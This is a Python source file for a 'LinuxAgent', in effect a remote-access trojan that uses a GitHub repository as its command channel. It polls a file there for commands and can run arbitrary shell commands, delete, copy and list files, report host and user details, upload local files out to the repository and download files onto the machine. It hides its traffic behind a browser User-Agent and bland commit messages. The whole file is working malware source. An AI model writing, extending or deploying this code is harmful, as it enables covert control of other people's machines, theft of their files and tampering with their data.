import base64
import datetime
import fcntl
import getpass
import hashlib
import os
import platform
import pwd
import random
import shutil
import subprocess
import threading
import time
import traceback
import requests


class Formatter:

    @staticmethod
    def now_str() -> str:
        return datetime.datetime.now().astimezone().strftime("%Y-%m-%d %H:%M:%S %Z")

    @staticmethod
    def whoami() -> str:
        try:
            proc = subprocess.run(
                ["whoami"],
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                text=True,
                timeout=5,
            )
            lines = [line.strip() for line in (proc.stdout or "").splitlines() if line.strip()]
            if lines:
                return lines[-1]
        except Exception:
            pass

        for env_key in ("USER", "LOGNAME", "USERNAME"):
            val = os.environ.get(env_key, "").strip()
            if val:
                return val

        euid = os.geteuid()
        try:
            return pwd.getpwuid(euid).pw_name
        except Exception:
            return f"uid:{euid}"

    @staticmethod
    def human_size(size_bytes: int) -> str:
        units = ["B", "KB", "MB", "GB", "TB"]
        size = float(size_bytes)
        for unit in units:
            if size < 1024.0 or unit == units[-1]:
                return f"{size_bytes:,} B" if unit == "B" else f"{size:.2f} {unit} ({size_bytes:,} B)"
            size /= 1024.0
        return f"{size_bytes} B"

    @staticmethod
    def report(title: str, sections: list[tuple[str, str]]) -> str:
        lines = [
            f"=== {title} ===",
            f"Time : {Formatter.now_str()}",
            f"User : {Formatter.whoami()}@{platform.node()}",
        ]

        for sec_title, sec_body in sections:
            lines.append("")
            lines.append(f"[{sec_title}]")
            body = sec_body.strip("\n") if sec_body else "(empty)"
            lines.append(body)

        return "\n".join(lines) + "\n"

    @staticmethod
    def error_report(action: str, ex: Exception) -> str:
        tb_lines = [line.rstrip() for line in traceback.format_exc().strip().splitlines()]
        indented_tb = "\n".join(f"  {line}" for line in tb_lines[-8:])
        return Formatter.report(
            title="Execution Exception",
            sections=[
                ("Action", action),
                ("Exception Type", type(ex).__name__),
                ("Error Message", str(ex) or "(no message)"),
                ("Traceback", indented_tb),
            ],
        )


class SingleInstanceLock:

    def __init__(self, lock_key: str):
        safe_key = hashlib.md5(lock_key.encode("utf-8")).hexdigest()[:12]
        user = getpass.getuser()
        self.lock_path = f"/tmp/linux_agent_{user}_{safe_key}.lock"
        self._fd = None

    def acquire(self) -> bool:
        try:
            self._fd = os.open(self.lock_path, os.O_CREAT | os.O_RDWR, 0o600)
            fcntl.flock(self._fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
            os.ftruncate(self._fd, 0)
            os.write(self._fd, f"{os.getpid()}\n".encode("utf-8"))
            return True
        except Exception:
            if self._fd is not None:
                try:
                    os.close(self._fd)
                except Exception:
                    pass
                self._fd = None
            return False

    def release(self):
        if self._fd is not None:
            try:
                fcntl.flock(self._fd, fcntl.LOCK_UN)
            except Exception:
                pass
            try:
                os.close(self._fd)
            except Exception:
                pass
            self._fd = None


class GitHubIO:

    @staticmethod
    def _headers(token: str, auth_type: str = "Bearer") -> dict:
        return {
            "Authorization": f"{auth_type} {token}",
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64)",
            "Cache-Control": "no-cache, no-store, must-revalidate",
            "Pragma": "no-cache",
            "Connection": "close",
        }

    @staticmethod
    def get_file_sha(token: str, owner: str, repo: str, path: str) -> str | None:
        url = f"https://api.github.com/repos/{owner}/{repo}/contents/{path}"
        try:
            resp = requests.get(url, headers=GitHubIO._headers(token, "token"), timeout=15)
            if resp.status_code == 200:
                return resp.json().get("sha")
        except Exception:
            pass
        return None

    @staticmethod
    def send_request(url: str, token: str, payload: dict) -> bool:
        headers = GitHubIO._headers(token, "Bearer")
        headers["User-Agent"] = "PythonLinuxAgent"
        headers["Content-Type"] = "application/json"
        try:
            resp = requests.put(url, headers=headers, json=payload, timeout=20)
            return resp.status_code in (200, 201)
        except Exception:
            return False

    @staticmethod
    def write_text_file(token: str, owner: str, repo: str, path: str, content: str, commit_msg: str = "update") -> bool:
        url = f"https://api.github.com/repos/{owner}/{repo}/contents/{path}"
        b64_content = base64.b64encode(content.encode("utf-8")).decode("utf-8")
        sha = GitHubIO.get_file_sha(token, owner, repo, path)

        payload = {
            "message": commit_msg,
            "content": b64_content,
        }
        if sha:
            payload["sha"] = sha

        return GitHubIO.send_request(url, token, payload)

    @staticmethod
    def read_text_file(token: str, owner: str, repo: str, path: str) -> str | None:
        url = f"https://api.github.com/repos/{owner}/{repo}/contents/{path}"
        with requests.Session() as session:
            try:
                resp = session.get(url, headers=GitHubIO._headers(token, "Bearer"), timeout=20)
                if resp.status_code != 200:
                    return None
                data = resp.json()
                if data and "content" in data:
                    b64_str = data["content"].replace("\n", "").replace("\r", "").strip()
                    if not b64_str:
                        return ""
                    return base64.b64decode(b64_str).decode("utf-8")
            except Exception:
                pass
        return None

    @staticmethod
    def upload_binary_file(token: str, owner: str, repo: str, local_path: str, remote_path: str | None = None) -> str:
        if not remote_path:
            remote_path = os.path.basename(local_path)

        if not os.path.isfile(local_path):
            raise FileNotFoundError(f"Local file does not exist: {local_path}")

        with open(local_path, "rb") as f:
            raw = f.read()
        b64_content = base64.b64encode(raw).decode("utf-8")
        url = f"https://api.github.com/repos/{owner}/{repo}/contents/{remote_path}"
        sha = GitHubIO.get_file_sha(token, owner, repo, remote_path)
        payload = {"message": f"upload {remote_path}", "content": b64_content}
        if sha:
            payload["sha"] = sha

        ok = GitHubIO.send_request(url, token, payload)
        if not ok:
            raise RuntimeError(f"GitHub API rejected upload for {remote_path}")

        return Formatter.report(
            title="File Upload Success",
            sections=[
                (
                    "Transfer Details",
                    f"Local Path  : {local_path}\n"
                    f"Remote Path : {remote_path}\n"
                    f"File Size   : {Formatter.human_size(len(raw))}",
                )
            ],
        )

    @staticmethod
    def download_binary_file_to_local(token: str, owner: str, repo: str, github_path: str, local_save_path: str) -> str:
        url = f"https://api.github.com/repos/{owner}/{repo}/contents/{github_path}"
        resp = requests.get(url, headers=GitHubIO._headers(token, "token"), timeout=20)
        resp.raise_for_status()
        data = resp.json()
        b64_str = data.get("content", "").replace("\\n", "").replace("\n", "").replace("\r", "").strip()
        file_bytes = base64.b64decode(b64_str)

        parent_dir = os.path.dirname(local_save_path)
        if parent_dir:
            os.makedirs(parent_dir, exist_ok=True)

        with open(local_save_path, "wb") as f:
            f.write(file_bytes)

        return Formatter.report(
            title="File Download Success",
            sections=[
                (
                    "Transfer Details",
                    f"Remote Path : {github_path}\n"
                    f"Local Path  : {local_save_path}\n"
                    f"File Size   : {Formatter.human_size(len(file_bytes))}",
                )
            ],
        )


class LinuxFileManager:

    @staticmethod
    def delete_file(file_path: str) -> str:
        if not (os.path.isfile(file_path) or os.path.islink(file_path)):
            raise FileNotFoundError(f"Target file does not exist: {file_path}")
        os.remove(file_path)
        return Formatter.report(
            title="File Delete Success",
            sections=[("Deleted Path", file_path)],
        )

    @staticmethod
    def copy_file(source_file_path: str, destination_file_path: str) -> str:
        if not os.path.isfile(source_file_path):
            raise FileNotFoundError(f"Source file does not exist: {source_file_path}")
        dest_dir = os.path.dirname(destination_file_path)
        if dest_dir:
            os.makedirs(dest_dir, exist_ok=True)
        shutil.copy2(source_file_path, destination_file_path)
        file_size = os.path.getsize(destination_file_path)
        return Formatter.report(
            title="File Copy Success",
            sections=[
                (
                    "Copy Details",
                    f"Source Path      : {source_file_path}\n"
                    f"Destination Path : {destination_file_path}\n"
                    f"File Size        : {Formatter.human_size(file_size)}",
                )
            ],
        )

    @staticmethod
    def get_path_info(directory_path: str) -> str:
        if not os.path.isdir(directory_path):
            raise NotADirectoryError(f"Directory does not exist: {directory_path}")

        dirs = sorted(LinuxFileManager._safe_dirs(directory_path), key=lambda p: os.path.basename(p).lower())
        files = sorted(LinuxFileManager._safe_files(directory_path), key=lambda p: os.path.basename(p).lower())

        dir_lines = []
        for d in dirs:
            name = os.path.basename(d)
            try:
                mtime = datetime.datetime.fromtimestamp(os.path.getmtime(d)).strftime("%Y-%m-%d %H:%M:%S")
                dir_lines.append(f"  {mtime}   <DIR>          {name}/")
            except PermissionError:
                dir_lines.append(f"  {'-' * 19}   <Denied>       {name}/")
            except Exception as ex:
                dir_lines.append(f"  {'-' * 19}   <Error>        {name}/ ({ex})")

        file_lines = []
        for f in files:
            name = os.path.basename(f)
            try:
                stat = os.stat(f, follow_symlinks=False)
                mtime = datetime.datetime.fromtimestamp(stat.st_mtime).strftime("%Y-%m-%d %H:%M:%S")
                size_str = f"{stat.st_size:>12,}"
                file_lines.append(f"  {mtime}   {size_str} B   {name}")
            except PermissionError:
                file_lines.append(f"  {'-' * 19}   {'<Denied>':>14}   {name}")
            except Exception as ex:
                file_lines.append(f"  {'-' * 19}   {'<Error>':>14}   {name} ({ex})")

        current_size = LinuxFileManager._calc_size(directory_path, recursive=False)
        total_size = LinuxFileManager._calc_size(directory_path, recursive=True)

        summary_text = (
            f"Target Directory : {os.path.abspath(directory_path)}\n"
            f"Subdirectories   : {len(dirs)}\n"
            f"Files            : {len(files)}\n"
            f"Current Size     : {Formatter.human_size(current_size)}\n"
            f"Total Size       : {Formatter.human_size(total_size)}"
        )

        sys_text = (
            f"OS Version   : {platform.platform()}\n"
            f"Machine Name : {platform.node()}\n"
            f"User Name    : {Formatter.whoami()}"
        )

        return Formatter.report(
            title="Directory and System Info",
            sections=[
                ("Directory Summary", summary_text),
                ("Subdirectories", "\n".join(dir_lines) if dir_lines else "  (none)"),
                ("Files", "\n".join(file_lines) if file_lines else "  (none)"),
                ("System Environment", sys_text),
            ],
        )

    @staticmethod
    def _safe_dirs(path: str) -> list[str]:
        try:
            with os.scandir(path) as it:
                return [entry.path for entry in it if entry.is_dir(follow_symlinks=False)]
        except Exception:
            return []

    @staticmethod
    def _safe_files(path: str) -> list[str]:
        try:
            with os.scandir(path) as it:
                return [entry.path for entry in it if entry.is_file(follow_symlinks=False)]
        except Exception:
            return []

    @staticmethod
    def _calc_size(path: str, recursive: bool) -> int:
        total = 0
        try:
            for f in LinuxFileManager._safe_files(path):
                try:
                    total += os.path.getsize(f)
                except Exception:
                    pass
            if recursive:
                for d in LinuxFileManager._safe_dirs(path):
                    total += LinuxFileManager._calc_size(d, recursive=True)
        except Exception:
            pass
        return total


class LinuxCommandExecutor:

    @staticmethod
    def run_shell(program: str, args_str: str, github: list[str], timeout: int = 120):
        token, owner, repo = github[0], github[1], github[2]
        try:
            if os.path.basename(program) in ("sh", "bash") and args_str.startswith("-c "):
                cmd_list = [program, "-c", args_str[3:]]
            else:
                cmd_list = [program] + (args_str.split() if args_str else [])

            proc = subprocess.run(
                cmd_list,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                timeout=timeout,
            )
            raw_out = proc.stdout.strip("\n") if proc.stdout and proc.stdout.strip() else "(command completed with no output)"
            report_text = Formatter.report(
                title="Shell Execution Result",
                sections=[
                    (
                        "Execution Summary",
                        f"Command   : {program} {args_str}\n"
                        f"Exit Code : {proc.returncode}",
                    ),
                    ("Output", raw_out),
                ],
            )
            GitHubIO.write_text_file(token, owner, repo, "test.txt", report_text, commit_msg="echo shell result")
        except Exception as ex:
            err_report = Formatter.error_report(f"shell -> {program} {args_str}", ex)
            GitHubIO.write_text_file(token, owner, repo, "test.txt", err_report, commit_msg="echo shell exception")


class LinuxAgent:

    @staticmethod
    def _spawn(fn, *args):
        t = threading.Thread(target=fn, args=args, daemon=True)
        t.start()

    @staticmethod
    def _send_test_txt(token: str, owner: str, repo: str, content: str, commit_msg: str = "echo"):
        GitHubIO.write_text_file(token, owner, repo, "test.txt", content, commit_msg=commit_msg)

    @staticmethod
    def _clear_cmd(token: str, owner: str, repo: str):
        GitHubIO.write_text_file(token, owner, repo, "test1.txt", "", commit_msg="clear command")

    @staticmethod
    def run(github: list[str], lock_key: str | None = None):
        token, owner, repo = github[0], github[1], github[2]
        locker = SingleInstanceLock(lock_key or f"{owner}/{repo}")
        if not locker.acquire():
            return

        try:
            startup_msg = Formatter.report(
                title="Agent Startup",
                sections=[
                    (
                        "Agent Info",
                        f"Status  : Online and polling\n"
                        f"PID     : {os.getpid()}\n"
                        f"OS      : {platform.platform()}",
                    )
                ],
            )
            LinuxAgent._send_test_txt(token, owner, repo, startup_msg, commit_msg="startup time and whoami")
            LinuxAgent._clear_cmd(token, owner, repo)

            while True:
                time.sleep(random.randint(8, 12))
                try:
                    raw_cmd = GitHubIO.read_text_file(token, owner, repo, "test1.txt")
                    if not raw_cmd or not raw_cmd.strip():
                        continue

                    lines = [line.rstrip("\r") for line in raw_cmd.splitlines()]
                    cmd = lines[0].strip()

                    LinuxAgent._clear_cmd(token, owner, repo)

                    try:
                        if cmd == "dir":
                            if len(lines) < 2 or not lines[1].strip():
                                raise ValueError("Missing directory path for 'dir' (line 2)")
                            report_text = LinuxFileManager.get_path_info(lines[1].strip())
                            LinuxAgent._send_test_txt(token, owner, repo, report_text, "echo dir")

                        elif cmd == "delete":
                            if len(lines) < 2 or not lines[1].strip():
                                raise ValueError("Missing file path for 'delete' (line 2)")
                            report_text = LinuxFileManager.delete_file(lines[1].strip())
                            LinuxAgent._send_test_txt(token, owner, repo, report_text, "echo delete")

                        elif cmd == "copy":
                            if len(lines) < 3 or not lines[1].strip() or not lines[2].strip():
                                raise ValueError("Missing source (line 2) or destination (line 3) path for 'copy'")
                            report_text = LinuxFileManager.copy_file(lines[1].strip(), lines[2].strip())
                            LinuxAgent._send_test_txt(token, owner, repo, report_text, "echo copy")

                        elif cmd == "upload":
                            if len(lines) < 2 or not lines[1].strip():
                                raise ValueError("Missing local file path for 'upload' (line 2)")
                            remote_name = lines[2].strip() if len(lines) >= 3 and lines[2].strip() else None
                            report_text = GitHubIO.upload_binary_file(token, owner, repo, lines[1].strip(), remote_name)
                            LinuxAgent._send_test_txt(token, owner, repo, report_text, "echo upload")

                        elif cmd == "download":
                            if len(lines) < 3 or not lines[1].strip() or not lines[2].strip():
                                raise ValueError("Missing remote (line 2) or local (line 3) path for 'download'")
                            report_text = GitHubIO.download_binary_file_to_local(
                                token, owner, repo, lines[1].strip(), lines[2].strip()
                            )
                            LinuxAgent._send_test_txt(token, owner, repo, report_text, "echo download")

                        elif cmd == "shell":
                            if len(lines) < 3 or not lines[1].strip():
                                raise ValueError("Missing program (line 2) or arguments (line 3) for 'shell'")
                            LinuxAgent._spawn(LinuxCommandExecutor.run_shell, lines[1].strip(), lines[2].strip(), github)

                        else:
                            raise ValueError(f"Unsupported command: {cmd}")

                    except Exception as cmd_ex:
                        err_report = Formatter.error_report(f"execute command '{cmd}'", cmd_ex)
                        LinuxAgent._send_test_txt(token, owner, repo, err_report, commit_msg="echo cmd exception")

                except Exception as loop_ex:
                    try:
                        err_report = Formatter.error_report("poll/dispatch loop", loop_ex)
                        LinuxAgent._send_test_txt(token, owner, repo, err_report, commit_msg="echo loop exception")
                    except Exception:
                        pass
        finally:
            locker.release()


if __name__ == "__main__":
    LinuxAgent.run(github_config)